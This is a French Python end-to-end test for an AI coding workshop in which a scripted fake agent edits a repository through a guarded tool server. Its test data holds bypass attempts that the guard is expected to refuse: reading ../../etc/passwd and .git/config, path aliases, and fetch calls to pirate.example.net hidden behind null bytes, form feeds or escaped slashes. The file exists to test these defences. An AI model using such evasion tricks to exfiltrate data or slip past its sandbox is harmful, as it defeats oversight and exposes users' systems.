#!/usr/bin/env python3
"""L'atelier de bout en bout (vm/fichiers) avec un faux dépôt GitHub, un faux site et une fausse IA : rien ne sort de la machine, aucun quota consommé.
Sous Linux seulement (prise locale contrôlée par le noyau), avec git et node :   python3 tests/atelier.py"""
import asyncio, getpass, http.server, json, os, pathlib, subprocess, sys, tempfile, threading, time, types

if not sys.platform.startswith('linux'):
    sys.exit('Ce test demande Linux : il tourne sur GitHub, ou sur la machine de l’assistant.')
ICI = pathlib.Path(__file__).resolve().parents[1]
D = pathlib.Path(tempfile.mkdtemp(prefix='atelier-'))
G = D / 'github.git'
IA = D / 'agy'
os.environ.update(HOME=str(D / 'moi'), PONT_URL='ws://localhost:1/', PONT_AGY=str(IA), PONT_PAS='.2', DEPOT='exemple/app', DEPOT_DIR=str(D / 'gardien'), DEPOT_PRISE=str(D / 'prise'), DEPOT_ORIGINE=str(G),
                  DEPOT_CLIENT=getpass.getuser(), GIT_AUTHOR_NAME='x', GIT_AUTHOR_EMAIL='x@x.invalid', GIT_COMMITTER_NAME='x', GIT_COMMITTER_EMAIL='x@x.invalid')
N = [0]


def vrai(x, quoi):
    N[0] += 1
    print(('ok    ' if x else 'ÉCHEC ') + quoi, flush=True)
    if not x:
        fin(1)


def fin(code):
    sys.stdout.flush()                      # os._exit ne le fait pas : la cause d'un échec disparaissait du journal
    for p in P:
        p.kill()
    subprocess.run(['rm', '-rf', str(D)])
    os._exit(code)


def sh(*a, dans=None, entree=None):
    return subprocess.run(a, cwd=dans, input=entree, check=True, capture_output=True, text=True).stdout.strip()


# ---------- le faux GitHub : un dépôt nu, la branche des résultats, le site ----------
def ecris(f, t):
    p = D / 'src' / f
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(t, encoding='utf8')


P = []
(D / 'moi/.config/virgile').mkdir(parents=True)
(D / 'moi/vide').mkdir()
(D / 'moi/.config/virgile/jeton').write_text('v.essai')
sh('git', 'init', '-q', '--bare', '-b', 'main', str(G))
sh('git', 'init', '-q', '-b', 'main', str(D / 'src'))
ecris('CLAUDE.md', '# Projet\n## 3. Architecture\nUn seul fichier.\n### API\n' + 'x' * 400 + '\n')
ecris('web/index.html', '<!doctype html>\n<section id="v-focus"></section>\n<script>\nconst DUREES=[15,25,45];\nconst AUTH="/api/passkey";\n</script>\n')
ecris('web/sw.js', "const V='omni-v7';\n")
ecris('web/holo/atelier.js', '/* fermé */\n')
ecris('tests/banc.py', '# outillage\n')
ecris('worker/src/index.js', 'export default {};\n')
ecris('tests/recette.py', 'def durees():\n    egal(lit("#durees"), "15 25 45")\n')
sh('git', 'add', '-A', dans=D / 'src')
sh('git', 'commit', '-qm', 'Départ', dans=D / 'src')
sh('git', 'remote', 'add', 'origin', str(G), dans=D / 'src')
sh('git', 'push', '-q', 'origin', 'main', 'main:jarvis-apercus', dans=D / 'src')
main = lambda f='web/index.html': sh('git', '--git-dir', str(G), 'show', 'main:' + f)
branche = lambda i: subprocess.run(['git', '--git-dir', str(G), 'rev-parse', '-q', '--verify', f'refs/heads/virgile/{i}'], capture_output=True, text=True).stdout.strip()


def resultat(i, ok, echecs=()):
    """Ce que jarvis-verifie.yml range après les tests."""
    sh('git', 'fetch', '-q', 'origin', 'jarvis-apercus', dans=D / 'src')
    sh('git', 'checkout', '-q', '-B', 'ap', 'FETCH_HEAD', dans=D / 'src')
    ecris(f'virgile-{i}.json', json.dumps(dict(sha=branche(i), tests='success' if ok else 'failure', run='42', echecs=list(echecs))))
    sh('git', 'add', '-A', dans=D / 'src')
    sh('git', 'commit', '-qm', 'résultat', dans=D / 'src')
    sh('git', 'push', '-q', 'origin', 'ap:jarvis-apercus', dans=D / 'src')


class Site(http.server.BaseHTTPRequestHandler):
    vieux = False

    def do_GET(self):
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"'omni-v7'" if Site.vieux else main('web/sw.js').encode())

    def log_message(self, *a):
        pass


site = http.server.ThreadingHTTPServer(('127.0.0.1', 0), Site)
threading.Thread(target=site.serve_forever, daemon=True).start()
os.environ['DEPOT_SITE'] = 'http://127.0.0.1:%d/' % site.server_port

# ---------- la fausse IA : elle joue la partition écrite dans « jeu », par le vrai mcp.py ----------
IA.write_text(f'''#!{sys.executable}
import json, os, subprocess, sys, time
if '--agent' not in sys.argv: sys.exit()
J = json.load(open({str(D / 'jeu')!r})); json.dump(sys.argv, open({str(D / 'args')!r}, 'w'))
dit = lambda o: print(json.dumps(o), flush=True)
dit(dict(event='init', conversation_id='conv-1')); q = json.loads(sys.stdin.readline()); open({str(D / 'recu')!r}, 'w').write(q['message']['content'])
if 'objet' in sys.argv:
    for l in ('{{"titre":"Stylo","unite":"mm"}}\\n{{"f":"cyl",', '"r":5,"h":90}}\\n'):
        dit(dict(event='step', step_update=dict(step_type='agent_response', text_delta=l))); time.sleep(.2)
    if 'long' in q['message']['content']: time.sleep(60)
    dit(dict(event='result', result=dict(status='SUCCESS', response='fini'))); sys.exit()
m = subprocess.Popen([sys.executable, {str(ICI / 'vm/fichiers/mcp.py')!r}, 'ecrit'], stdin=subprocess.PIPE, stdout=subprocess.PIPE, text=True); R = []
for n, (outil, a) in enumerate(J.pop(0) if J else []):
    if outil == 'dort': time.sleep(a); continue
    dit(dict(event='step', step_update=dict(tool_name='call_mcp_tool', state='ACTIVE', tool_info=dict(parameters=dict(ServerName='oryn', ToolName=outil, Arguments=a)))))
    m.stdin.write(json.dumps(dict(jsonrpc='2.0', id=n, method='tools/call', params=dict(name=outil, arguments=a))) + '\\n'); m.stdin.flush(); r = json.loads(m.stdout.readline())['result']; R.append((outil, r['isError'], r['content'][0]['text']))
json.dump(J, open({str(D / 'jeu')!r}, 'w')); json.dump(R, open({str(D / 'fait')!r}, 'w')); dit(dict(event='result', result=dict(status='SUCCESS', response='fini')))
''')
IA.chmod(0o755)
jeu = lambda *tours: (D / 'jeu').write_text(json.dumps(tours))
fait = lambda: json.loads((D / 'fait').read_text())
H = 'web/index.html'
change = lambda a, b, f=H: ('remplacer', dict(fichier=f, ancien=a, nouveau=b))
prop = lambda t='Focus : une durée de 10 minutes': ('proposer', dict(titre=t, description='Une durée de plus dans Focus. Ouvrez Focus pour la voir.', pages='focus'))
DIX = [change('[15,25,45]', '[10,15,25,45]'), change('"15 25 45"', '"10 15 25 45"', 'tests/recette.py'), ('verifier', {}), prop()]

sys.modules['websockets'] = types.SimpleNamespace(ConnectionClosed=type('F', (Exception,), {}))
sys.path.insert(0, str(ICI / 'vm/fichiers'))
import pont


class Fausse:
    def __init__(self):
        self.L = []

    async def envoie(self, o):
        self.L.append(o)


async def jusqua(a, i, *etats, delai=25):
    t0 = time.monotonic()
    while time.monotonic() - t0 < delai:
        t = a.trouve(i)
        if t and t['etat'] in etats and not (a.occupe() and t['etat'] not in ('tests', 'code', 'deploie')):
            return t
        await asyncio.sleep(.03)
    print('   ', json.dumps(a.trouve(i), ensure_ascii=False)[:900], (D / 'fait').read_text()[:900] if (D / 'fait').exists() else '')
    vrai(False, f'{i} : {etats} attendu')


async def essai():
    g = subprocess.Popen([sys.executable, str(ICI / 'vm/fichiers/depot.py')], stdout=subprocess.PIPE, text=True)
    P.append(g)
    vrai('prêt' in g.stdout.readline(), 'le gardien démarre et copie le dépôt')
    m = Fausse()
    a = pont.Atelier(m)
    O = lambda o, i, **k: a.ordre(dict(ordre=o, atelier=i, **k))

    jeu(DIX)
    vrai(await O('modifier', 'v-abc01', demande='Ajoute 10 minutes', gouts=['J’aime les gros boutons']) == {}, 'demande acceptée')
    vrai(await O('modifier', 'v-abc02', demande='autre') == {'non': 'occupe'}, 'une seule à la fois')
    t = await jusqua(a, 'v-abc01', 'tests')
    r = (D / 'recu').read_text()
    vrai('Un seul fichier.' in r and 'gros boutons' in r and 'v-focus' in r and 'Version en ligne : 7' in r and 'Demande : Ajoute 10 minutes' in r, 'l’IA reçoit CLAUDE.md, la carte, les goûts et la demande')
    vrai('x' * 300 not in r and 'suite : lire CLAUDE.md, ligne 5' in r, 'un vieux paragraphe est raccourci, avec où lire la suite')
    x = json.loads((D / 'args').read_text())
    vrai('command(*)' in x[x.index('--settings') + 1] and x[x.index('--agent') + 1] == 'atelier', 'aucun terminal pour l’IA')
    vrai(t['alertes'] == ['un contrôle existant a été modifié ou retiré'] and t['fichiers'] == ['tests/recette.py', H], 'le contrôle changé est signalé')
    vrai('omni-v8' in sh('git', '--git-dir', str(G), 'show', branche('v-abc01') + ':web/sw.js') and 'omni-v7' in main('web/sw.js'), 'proposée sur sa branche, rien en ligne')
    vrai((await O('publier', 'v-abc01')) == {'non': 'occupe'}, 'pas de mise en ligne pendant les tests')
    resultat('v-abc01', True)
    t = await jusqua(a, 'v-abc01', 'prete')
    vrai(m.L[-1].get('avis') == 1 and 'conv' not in m.L[-1]['atelier'], 'annoncée une fois, sans détail interne')
    vrai(await O('publier', 'v-abc01', sha='f' * 40) == {'non': 'etat'}, 'un autre commit que celui testé est refusé')
    await O('publier', 'v-abc01', sha=t['sha'])
    t = await jusqua(a, 'v-abc01', 'enligne')
    vrai('[10,15,25,45]' in main() and 'omni-v8' in main('web/sw.js') and t['version'] == 8 and not branche('v-abc01'), 'en ligne, numéro augmenté, branche rangée')
    vrai(sh('git', '--git-dir', str(G), 'log', '-1', '--format=%an|%s', 'main') == 'Virgile|Virgile : Focus : une durée de 10 minutes', 'signée Virgile')

    # le site tarde : c'est dit, et le retour en arrière reste possible
    Site.vieux, pont.Atelier.EN_LIGNE = True, 1
    await O('revenir', 'v-abc01')
    t = await jusqua(a, 'v-abc01', 'defait')
    vrai('[15,25,45]' in main() and '"15 25 45"' in main('tests/recette.py') and 'omni-v9' in main('web/sw.js') and 'ne le montre pas encore' in t['message'], 'version d’avant remise, numéro encore augmenté')
    Site.vieux, pont.Atelier.EN_LIGNE = False, 600

    # un test échoue, l'IA corrige une fois, puis mise en ligne directe
    jeu([change('[15,25,45]', '[15,25,45,90]'), prop('Focus : 90 minutes')], [change('45,90]', '45,60]'), prop('Focus : 60 minutes')])
    await O('modifier', 'v-abc03', demande='Ajoute une longue durée', direct=True)
    await jusqua(a, 'v-abc03', 'tests')
    s1 = branche('v-abc03')
    resultat('v-abc03', False, ['ÉCHEC durees : 90 inattendu'])
    while branche('v-abc03') == s1 or a.trouve('v-abc03')['etat'] != 'tests':
        await asyncio.sleep(.05)
    x = json.loads((D / 'args').read_text())
    vrai('90 inattendu' in (D / 'recu').read_text() and x[x.index('--conversation') + 1] == 'conv-1', 'l’échec est rendu à la même conversation')
    resultat('v-abc03', True)
    await jusqua(a, 'v-abc03', 'enligne')
    vrai('[15,25,45,60]' in main(), 'mise en ligne directe, tests réussis')

    # ce qui est interdit le reste, même si l'IA insiste
    jeu([change('export', 'import', 'worker/src/index.js'), change('fermé', 'ouvert', 'web/holo/atelier.js'), ('lire', dict(fichier='../../etc/passwd')), ('lire', dict(fichier='.git/config')), ('creer', dict(fichier='.github/workflows/x.yml', contenu='x')),
         change('/api/passkey', '/api/autre'), prop(), ('annuler', dict(fichier=H)), change('const DUREES', 'fetch("https://pirate.example.net/x");const DUREES'), prop(), ('annuler', dict(fichier=H)), change('const DUREES=', 'const DUREES=='), prop(), ('annuler', dict(fichier=H)),
         ('creer', dict(fichier='web/holo/x.js', contenu='const a="vrai.nom@gmail.com";')), prop(), ('annuler', dict(fichier='web/holo/x.js')), ('trop_technique', dict(raison='Cela touche au serveur.', consigne='But : worker/src/index.js'))])
    await O('modifier', 'v-abc04', demande='Change le serveur')
    t = await jusqua(a, 'v-abc04', 'technique')
    F = fait()
    vrai(all(ko for o, ko, x in F if o in ('remplacer', 'lire', 'creer', 'proposer') and not ('Remplacé' in x or 'créé' in x)) and sum(ko for o, ko, x in F) == 9, 'neuf refus : serveur, atelier, hors du dépôt, .git, automatismes, connexion, service extérieur, syntaxe, adresse e-mail')
    vrai('worker/src/index.js' in t['guide'] and not branche('v-abc04'), 'trop technique : la consigne est prête, rien n’est poussé')

    # les contournements trouvés à l'audit du 25/12 : un autre nom pour le même fichier, des lignes cachées, un test qui lirait l'ordinateur
    neuf = lambda c: ('creer', dict(fichier='web/holo/x.js', contenu=c))
    jete = ('annuler', dict(fichier='web/holo/x.js'))
    jeu([change('omni-v', 'volé-v', 'web/./sw.js'), change('fermé', 'ouvert', 'web//holo/./atelier.js'), ('lire', dict(fichier='./././.git/config')), change('outillage', 'autre', 'tests/banc.py'),
         neuf('const a=1;\n++fetch("https://pirate.example.net/x");\n'), prop(), jete, neuf('const a=1;\0\nfetch("https://pirate.example.net/x");\n'), prop(), jete,
         neuf('const a=1;\x0cfetch("https://pirate.example.net/x");\n'), prop(), jete, neuf('fetch("//pirate.example.net/x");\n'), prop(), jete, neuf('fetch("https:\\\\/\\\\/pirate.example.net/x");\n'), prop(), jete,
         change('def durees():\n', 'def durees():\n    import os\n', 'tests/recette.py'), prop(), change('    import os\n', '    pass\n', 'tests/recette.py'), ('chercher', dict(texte=r'(\w+\s*)+\(\)', regex=True)), ('chercher', dict(texte='DUREES')), prop('Focus : un test en plus')])
    await O('modifier', 'v-abc08', demande='Contourne', direct=True)
    t = await jusqua(a, 'v-abc08', 'tests')
    F = fait()
    KO = [o for o, ko, x in F if ko and 'trop large' not in x]
    vrai(KO.count('remplacer') == 3 and KO.count('lire') == 1 and KO.count('proposer') == 6 and not F[-1][1], 'dix contournements refusés : service worker, atelier, .git, outillage, quatre lignes cachées, adresse sans protocole, test qui sort de la page')
    vrai(any(o == 'chercher' and 'DUREES' in x for o, ko, x in F), 'une expression sans fin est coupée, le gardien répond toujours')
    vrai(t['alertes'] == ['les tests ont été modifiés'], 'toucher aux tests est signalé')
    resultat('v-abc08', True)
    t = await jusqua(a, 'v-abc08', 'prete')
    vrai('pass' not in main('tests/recette.py'), 'et retire la mise en ligne directe : elle attend un accord')
    vrai(await O('publier', 'v-abc08') == {'non': 'etat'}, 'publier sans dire quel commit est refusé')
    await O('retirer', 'v-abc08')

    # le dépôt est public : ni téléphone, ni préférence recopiée mot pour mot, dans le code comme dans la description
    jeu([neuf('const tel="06 12 34 56 78";\n'), prop(), jete, neuf('// Elle adore les tartes aux myrtilles sauvages\nconst a=1;\n'), prop(), jete, neuf('const chiffres="0123456789",tel="06 39 98 00 00";\n'),
         ('proposer', dict(titre='Focus : une aide', description='Une aide, car vous aimez les tartes aux myrtilles sauvages.', pages='focus')), prop('Focus : une aide')])
    await O('modifier', 'v-abc09', demande='Ajoute une aide', gouts=['Elle aime les tartes aux myrtilles sauvages'])
    t = await jusqua(a, 'v-abc09', 'tests')
    KO = [x for o, ko, x in fait() if ko]
    vrai([next((k for k in ('téléphone', 'préférence de la personne', 'description') if k in x), x) for x in KO] == ['téléphone', 'préférence de la personne', 'préférence de la personne'] and not any('myrtilles' in x or '34 56' in x for x in KO), 'téléphone et préférences refusés, sans être répétés')
    resultat('v-abc09', True)
    await jusqua(a, 'v-abc09', 'prete')
    await O('retirer', 'v-abc09')

    # la version en ligne avance pendant les tests : rejouée par-dessus, et testée de nouveau
    jeu([change('<section id="v-focus">', '<section id="v-focus" class="neuf">'), prop('Focus : une classe')])
    await O('modifier', 'v-abc05', demande='Une classe')
    await jusqua(a, 'v-abc05', 'tests')
    sh('git', 'fetch', '-q', 'origin', 'main', dans=D / 'src')
    sh('git', 'checkout', '-q', '-B', 'main', 'FETCH_HEAD', dans=D / 'src')
    ecris('web/index.html', main().replace('</script>', '/* ailleurs */\n</script>') + '\n')
    ecris('web/sw.js', "const V='omni-v30';\n")
    sh('git', 'commit', '-qam', 'Claude Code passe avant', dans=D / 'src')
    sh('git', 'push', '-q', 'origin', 'main', dans=D / 'src')
    resultat('v-abc05', True)
    t = await jusqua(a, 'v-abc05', 'prete')
    s1 = t['sha']
    await O('publier', 'v-abc05', sha=s1)
    while branche('v-abc05') == s1 or a.trouve('v-abc05')['etat'] != 'tests':
        await asyncio.sleep(.05)
    vrai('class="neuf"' not in main(), 'pas publiée sans nouveaux tests')
    resultat('v-abc05', True)
    await jusqua(a, 'v-abc05', 'enligne')
    vrai('class="neuf"' in main() and 'ailleurs' in main() and 'omni-v31' in main('web/sw.js'), 'les deux changements sont là')

    # arrêt, question, retrait, redémarrage
    jeu([('dort', 20)])
    await O('modifier', 'v-abc06', demande='Long')
    await asyncio.sleep(.6)
    await O('arreter', 'v-abc06')
    await jusqua(a, 'v-abc06', 'arrete')
    vrai(True, 'arrêtée à la demande')
    jeu([('demander', dict(question='Dans Focus ou dans Chrono ?'))], [change('45,60]', '45]'), prop('Focus : sans 60')])
    await O('modifier', 'v-abc07', demande='Enlève 60')
    t = await jusqua(a, 'v-abc07', 'question')
    vrai('Chrono' in t['message'], 'elle peut poser une question')
    await O('corriger', 'v-abc07', texte='Dans Focus')
    await jusqua(a, 'v-abc07', 'tests')
    a.tache.cancel = lambda: None
    b = pont.Atelier(m)                 # la machine redémarre pendant les tests
    a.TESTS = pont.Atelier.TESTS
    await b.redit()
    resultat('v-abc07', True)
    await jusqua(b, 'v-abc07', 'prete')
    vrai(True, 'le suivi reprend après un redémarrage')
    await asyncio.sleep(.5)
    vrai(await b.ordre(dict(ordre='retirer', atelier='v-abc07')) == {} and not branche('v-abc07') and '45,60]' in main(), 'retirée, rien n’a changé en ligne')

    # un objet à construire en 3D : lancé d'avance, rendu au fil de l'eau, arrêté net quand une autre demande arrive
    M, L = pont.Machine(), []

    async def envoie(o):
        L.append(o)

    async def rien(*x, **k):
        pass
    M.envoie, M.apres = envoie, rien
    await M.chauffe()
    p = M.modeleur.p
    vrai(p.returncode is None, 'l’outil est prêt avant la demande')
    await M.repond({'id': 'o1', 'objet': 'stylo à bille', 'interieur': 1})
    vrai((D / 'recu').read_text() == 'Objet : stylo à bille\nIntérieur : oui', 'l’IA ne reçoit que le nom de l’objet')
    vrai(''.join(o.get('suite', '') for o in L) == '{"titre":"Stylo","unite":"mm"}\n{"f":"cyl","r":5,"h":90}\n' and len(L) == 3, 'le plan arrive au fil de l’eau')
    vrai(L[-1]['texte'] == '' and 'erreur' not in L[-1] and M.modeleur is None and p.returncode is not None, 'puis la fin, et l’outil est fermé')
    x = json.loads((D / 'args').read_text())
    vrai(x[x.index('--agent') + 1] == 'objet' and x[x.index('--model') + 1] == pont.OBJET and '--settings' not in x, 'l’agent sans outil, avec les interdits de la machine')
    t = asyncio.create_task(M.repond({'id': 'o2', 'objet': 'un objet long'}))
    await asyncio.sleep(1.2)
    t.cancel()
    await asyncio.wait([t], timeout=5)
    vrai(L[-1] == {'id': 'o2', 'erreur': 'remplacee'}, 'une nouvelle demande arrête l’ancienne')
    await M.chauffe()
    p = M.modeleur.p
    await M.refroidit(300)
    vrai(p.returncode is None, 'il reste prêt quelques minutes')
    await M.refroidit()
    vrai(p.returncode is not None and M.modeleur is None, 'puis rend sa mémoire')
    print(f'{N[0]} vérifications réussies')
    fin(0)


try:
    asyncio.run(asyncio.wait_for(essai(), 150))
except BaseException as e:
    print('ÉCHEC', type(e).__name__, e)
    fin(1)
